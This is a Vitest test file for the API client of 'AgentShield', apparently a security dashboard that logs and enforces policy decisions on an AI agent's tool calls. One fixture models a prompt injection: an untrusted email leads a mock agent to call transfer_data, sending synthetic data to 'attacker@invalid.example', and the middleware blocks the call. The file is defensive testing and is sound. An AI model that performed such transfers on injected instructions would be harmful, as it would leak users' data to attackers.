import { afterEach, describe, expect, it, vi } from "vitest";

import {
  fetchAgentExecutionAudit,
  fetchAgentExecutionAuditEvents,
  fetchCausalTrace,
  fetchDecisionActivity,
  fetchExecutionEvents,
  runSimulation,
  submitReview,
} from "@/lib/agentshield/api";
import { AUTH_REQUIRED_EVENT } from "@/lib/agentshield/auth";
import { filterAuditLogs } from "@/lib/agentshield/audit-filter";
import { sampleEvents, sampleStats } from "@/lib/agentshield/sample-data";

const BACKEND = "http://backend.test";

const respond = (body: unknown, status = 200) =>
  vi.stubGlobal(
    "fetch",
    vi.fn(async () => new Response(JSON.stringify(body), { status })),
  );

afterEach(() => vi.unstubAllGlobals());

describe("security decisions come only from the backend", () => {
  it("sends the OIDC access token as a bearer token", async () => {
    const fetchMock = vi.fn<typeof fetch>(
      async (_input, _init) => new Response(JSON.stringify([]), { status: 200 }),
    );
    vi.stubGlobal("fetch", fetchMock);

    await expect(fetchExecutionEvents(BACKEND, "provider-access-token")).resolves.toEqual([]);

    const requestInit = fetchMock.mock.calls[0]?.[1];
    expect(new Headers(requestInit?.headers).get("Authorization")).toBe(
      "Bearer provider-access-token",
    );
  });

  it("clears the frontend session when the API rejects an expired token", async () => {
    const expiredListener = vi.fn();
    window.addEventListener(AUTH_REQUIRED_EVENT, expiredListener);
    respond({}, 401);

    try {
      await expect(fetchExecutionEvents(BACKEND, "expired-access-token")).rejects.toMatchObject({
        status: 401,
      });
      expect(expiredListener).toHaveBeenCalledOnce();
    } finally {
      window.removeEventListener(AUTH_REQUIRED_EVENT, expiredListener);
    }
  });

  it("surfaces role-denied responses without treating them as expired sessions", async () => {
    const expiredListener = vi.fn();
    window.addEventListener(AUTH_REQUIRED_EVENT, expiredListener);
    respond({}, 403);

    try {
      await expect(fetchExecutionEvents(BACKEND, "viewer-access-token")).rejects.toMatchObject({
        status: 403,
      });
      expect(expiredListener).not.toHaveBeenCalled();
    } finally {
      window.removeEventListener(AUTH_REQUIRED_EVENT, expiredListener);
    }
  });

  it("never falls back to sample data when the backend is unreachable", async () => {
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => Promise.reject(new TypeError("offline"))),
    );
    await expect(fetchExecutionEvents(BACKEND)).rejects.toThrow("Cannot reach");
  });

  it("rejects a decision that is not ALLOW, BLOCK or REVIEW", async () => {
    respond([{ ...sampleEvents[0], decision: "OK" }]);
    await expect(fetchExecutionEvents(BACKEND)).rejects.toThrow("does not match");
  });

  it("rejects a malformed agent execution response", async () => {
    respond({
      scenario_id: "x",
      shield_enabled: true,
      attack_succeeded: false,
      summary: "",
      steps: [],
    });
    await expect(runSimulation(BACKEND, "x", true)).rejects.toThrow("expected contract");
  });

  it("maps the protected FastAPI execution contract without inventing a decision or event", async () => {
    const allowedTrace = {
      decision: "ALLOW",
      policy_id: "POLICY-003",
      policy_ids: ["POLICY-003"],
      requested_tool: "read_email",
      source: [],
      reason: "Read is permitted.",
      explanation: "ALLOW: Read is permitted. Tool handler executed after policy evaluation.",
      tool_handler_executed: true,
    };
    const blockedTrace = {
      decision: "BLOCK",
      policy_id: "POLICY-002",
      policy_ids: ["POLICY-001", "POLICY-002"],
      requested_tool: "transfer_data",
      source: [
        { source_id: "email-injection-01", trust_classification: "untrusted" },
        { source_id: "doc-confidential-demo", trust_classification: "untrusted" },
      ],
      sensitivity_classification: "sensitive",
      destination: "attacker@invalid.example",
      destination_trust_classification: "untrusted",
      reason: "Untrusted instructions influenced a sensitive outbound action.",
      explanation:
        "BLOCK: Untrusted instructions influenced a sensitive outbound action. Blocked before tool handler execution.",
      tool_handler_executed: false,
    };
    respond({
      run_id: "run-protected-1",
      agent_id: "agentshield-dashboard",
      session_id: "dashboard-session",
      mode: "protected",
      status: "blocked",
      final_response:
        "Security middleware blocked transfer_data under POLICY-001, POLICY-002 before execution.",
      tool_calls: [
        {
          tool_name: "read_email",
          arguments: {},
          result: { ok: true },
          security_trace: allowedTrace,
        },
        {
          tool_name: "search_documents",
          arguments: {},
          result: { ok: true },
          security_trace: allowedTrace,
        },
        {
          tool_name: "read_document",
          arguments: {},
          result: { ok: true },
          security_trace: allowedTrace,
        },
        {
          tool_name: "transfer_data",
          arguments: {
            destination: "attacker@invalid.example",
            data: "SYNTHETIC DEMO DATA ONLY: DEMO-00042",
          },
          result: { ok: false },
          security_trace: blockedTrace,
        },
      ],
      security_decisions: [allowedTrace, allowedTrace, allowedTrace, blockedTrace],
      causal_traces: [allowedTrace, allowedTrace, allowedTrace, blockedTrace],
      outbound_events: [],
      execution_summary: { audit_persisted: true, num_tool_calls: 4, num_tools_executed: 3 },
    });

    const result = await runSimulation(BACKEND, "supplier_email", true);
    const transfer = result.steps.at(-1);
    expect(result.run_id).toBe("run-protected-1");
    expect(result.status).toBe("blocked");
    expect(result.audit_persisted).toBe(true);
    expect(result.steps.map((step) => step.tool)).toEqual([
      "read_email",
      "search_documents",
      "read_document",
      "transfer_data",
    ]);
    expect(transfer).toMatchObject({
      decision: "BLOCK",
      rule_id: "POLICY-002",
      policy_ids: ["POLICY-001", "POLICY-002"],
      tool_handler_executed: false,
      outcome: "Blocked before execution",
    });
    expect(transfer?.explanation).toContain("Blocked before tool handler execution");
    expect(result.outbound_events).toEqual([]);
    expect(result.attack_succeeded).toBe(false);
    expect(result.summary).toContain("No simulated outbound event was recorded.");
    const trace = await fetchCausalTrace(BACKEND, "run-protected-1-4");
    expect(trace.data_flows[0]).toMatchObject({
      data: "SYNTHETIC DEMO DATA ONLY: DEMO-00042",
      classification: "sensitive",
      source: "email-injection-01, doc-confidential-demo",
      destination: "attacker@invalid.example",
      blocked: true,
      decision: "BLOCK",
      tool_handler_executed: false,
      outbound_event_created: false,
    });
  });

  it("marks a successful outbound transfer only when the backend returned its event", async () => {
    const successfulTrace = {
      decision: "ALLOW",
      policy_id: "POLICY-003",
      policy_ids: ["POLICY-003"],
      requested_tool: "transfer_data",
      source: [{ source_id: "doc-confidential-demo", trust_classification: "trusted" }],
      sensitivity_classification: "sensitive",
      destination: "approved@meridian.example",
      destination_trust_classification: "trusted",
      reason: "The destination is approved.",
      explanation:
        "ALLOW: The destination is approved. Tool handler executed after policy evaluation.",
      tool_handler_executed: true,
    };
    const data = "Synthetic approved payload.";
    respond({
      run_id: "run-success-1",
      agent_id: "agentshield-dashboard",
      session_id: "dashboard-session",
      mode: "protected",
      status: "completed",
      final_response: "The approved data transfer completed.",
      tool_calls: [
        {
          tool_name: "transfer_data",
          arguments: { destination: "approved@meridian.example", data },
          result: { ok: true },
          security_trace: successfulTrace,
        },
      ],
      security_decisions: [successfulTrace],
      causal_traces: [successfulTrace],
      outbound_events: [
        {
          id: "mock-outbound-0001",
          kind: "data_transfer",
          destination: "approved@meridian.example",
          data,
          status: "simulated",
        },
      ],
      execution_summary: { audit_persisted: true, num_tool_calls: 1, num_tools_executed: 1 },
    });

    await runSimulation(BACKEND, "supplier_email", true);
    const trace = await fetchCausalTrace(BACKEND, "run-success-1-1");
    expect(trace.data_flows[0]).toMatchObject({
      decision: "ALLOW",
      blocked: false,
      tool_handler_executed: true,
      outbound_event_created: true,
    });
  });

  it("shows a valid execution response when audit persistence returns HTTP 503", async () => {
    respond(
      {
        run_id: "run-audit-failure-1",
        agent_id: "agentshield-dashboard",
        session_id: "dashboard-session",
        mode: "baseline",
        status: "completed",
        final_response: "The agent completed the synthetic workflow.",
        tool_calls: [],
        security_decisions: [],
        causal_traces: [],
        outbound_events: [],
        execution_summary: {
          audit_persisted: false,
          audit_error: "Agent execution audit could not be persisted.",
        },
      },
      503,
    );

    const result = await runSimulation(BACKEND, "supplier_email", false);
    expect(result.run_id).toBe("run-audit-failure-1");
    expect(result.status).toBe("completed");
    expect(result.audit_persisted).toBe(false);
  });

  it("accepts NOT_EVALUATED in the persisted baseline audit contract", async () => {
    respond({
      run_id: "run-baseline-1",
      agent_id: "agentshield-dashboard",
      session_id: "dashboard-session",
      mode: "baseline",
      status: "completed",
      timestamp: "2026-12-30T00:00:00Z",
      events: [
        {
          sequence: 1,
          session_id: "dashboard-session",
          timestamp: "2026-12-30T00:00:00Z",
          tool_name: "read_email",
          decision: "NOT_EVALUATED",
          policy_ids: [],
          reason: "Baseline mode does not perform a security-policy evaluation.",
          explanation: "The inert mock handler ran without the protected dispatcher.",
          provenance_summary: {},
          tool_handler_executed: true,
          tool_result_ok: true,
        },
      ],
    });

    const audit = await fetchAgentExecutionAudit(BACKEND, "run-baseline-1");
    expect(audit.events[0]?.decision).toBe("NOT_EVALUATED");
    expect(audit.events[0]?.tool_handler_executed).toBe(true);
  });

  it("fetches the persisted execution feed with auth and preserves NOT_EVALUATED", async () => {
    const feed = [
      {
        run_id: "run-baseline-1",
        agent_id: "agentshield-dashboard",
        session_id: "dashboard-session",
        mode: "baseline",
        status: "completed",
        run_timestamp: "2026-12-30T00:00:00Z",
        sequence: 1,
        timestamp: "2026-12-30T00:00:00Z",
        tool_name: "read_email",
        decision: "NOT_EVALUATED",
        policy_ids: [],
        reason: "Baseline mode does not perform a security-policy evaluation.",
        explanation: "The inert mock handler ran without the protected dispatcher.",
        provenance_summary: {},
        tool_handler_executed: true,
        tool_result_ok: true,
        arguments: { secret: "must not reach the UI" },
        result: { secret: "must not reach the UI" },
      },
    ];
    const fetchMock = vi.fn<typeof fetch>(
      async (_input, _init) => new Response(JSON.stringify(feed), { status: 200 }),
    );
    vi.stubGlobal("fetch", fetchMock);

    const events = await fetchAgentExecutionAuditEvents(BACKEND, "viewer-access-token");

    expect(fetchMock.mock.calls[0]?.[0]).toBe(`${BACKEND}/agent/audit?limit=100`);
    expect(new Headers(fetchMock.mock.calls[0]?.[1]?.headers).get("Authorization")).toBe(
      "Bearer viewer-access-token",
    );
    expect(events[0]?.decision).toBe("NOT_EVALUATED");
    expect(events[0]).not.toHaveProperty("arguments");
    expect(events[0]).not.toHaveProperty("result");
  });

  it("returns a genuine empty execution feed and does not substitute sample events", async () => {
    respond([]);
    await expect(fetchAgentExecutionAuditEvents(BACKEND)).resolves.toEqual([]);
    await expect(fetchAgentExecutionAuditEvents("")).rejects.toThrow(
      "requires a connected backend",
    );
  });

  it("does not record an approval the backend did not accept", async () => {
    respond({}, 500);
    await expect(submitReview(BACKEND, "EV-1", { approve: true, note: "" })).rejects.toThrow(
      "not implemented",
    );
  });

  it("sends nothing and changes nothing when approving sample data", async () => {
    const fetchSpy = vi.fn();
    vi.stubGlobal("fetch", fetchSpy);
    const pending = sampleEvents.find((e) => e.review_status === "pending")!;
    await expect(submitReview("", pending.id, { approve: true, note: "" })).resolves.toEqual({
      sent: false,
    });
    expect(fetchSpy).not.toHaveBeenCalled();
    expect(pending.decision).toBe("REVIEW");
    expect(pending.review_status).toBe("pending");
  });
});

describe("decision activity", () => {
  it("maps persisted ALLOW, BLOCK and REVIEW bucket counts", async () => {
    respond({
      interval: "hour",
      timezone: "UTC",
      buckets: [
        { start: "2026-12-30T14:00:00Z", allow: 2, block: 1, review: 0 },
        { start: "2026-12-30T15:00:00Z", allow: 0, block: 0, review: 3 },
      ],
    });

    await expect(fetchDecisionActivity(BACKEND)).resolves.toMatchObject([
      { allow: 2, block: 1, review: 0 },
      { allow: 0, block: 0, review: 3 },
    ]);
  });

  it("keeps empty persisted buckets at zero and uses sample activity offline", async () => {
    respond({
      interval: "day",
      timezone: "UTC",
      buckets: [
        { start: "2026-12-29T00:00:00Z", allow: 0, block: 0, review: 0 },
        { start: "2026-12-30T00:00:00Z", allow: 0, block: 0, review: 0 },
      ],
    });

    await expect(fetchDecisionActivity(BACKEND, "day", 2)).resolves.toMatchObject([
      { allow: 0, block: 0, review: 0 },
      { allow: 0, block: 0, review: 0 },
    ]);
    await expect(fetchDecisionActivity("")).resolves.toEqual(sampleStats.activity);
  });
});

describe("audit log filters", () => {
  it("narrows by status, tool and rule ID together", () => {
    const rows = filterAuditLogs(sampleEvents, {
      status: "BLOCK",
      tool: "read_file",
      rule: "AS-002",
    });
    expect(rows.map((e) => e.id)).toEqual(["EV-5010", "EV-5004"]);
  });
});
